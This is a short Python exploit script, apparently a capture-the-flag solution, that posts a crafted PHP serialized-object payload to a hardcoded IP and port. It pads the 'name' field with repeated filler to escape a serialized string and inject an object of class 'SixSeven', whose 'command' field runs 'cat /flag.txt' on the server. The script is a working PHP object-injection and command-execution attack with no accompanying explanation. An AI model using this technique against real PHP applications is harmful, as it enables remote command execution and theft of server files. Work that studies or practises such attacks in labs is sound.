import requests

URL = 'http://45.122.249.68:10389/'
CMD = 'cat /flag.txt'

payload = (
    '";s:4:"wish";O:8:"SixSeven":1:{'
    's:4:"data";a:2:{'
    's:6:"params";s:9:"loveiswar";'
    f's:7:"command";s:{len(CMD)}:"{CMD}";'
    '}}}'
)

if (len(payload) % 5):
    payload += " " * (5 - len(payload) % 5)

name = "devobass" * (len(payload) // 5) + payload
r = requests.post(URL, data={"name":name, "wish":"wish"})
print(r.text)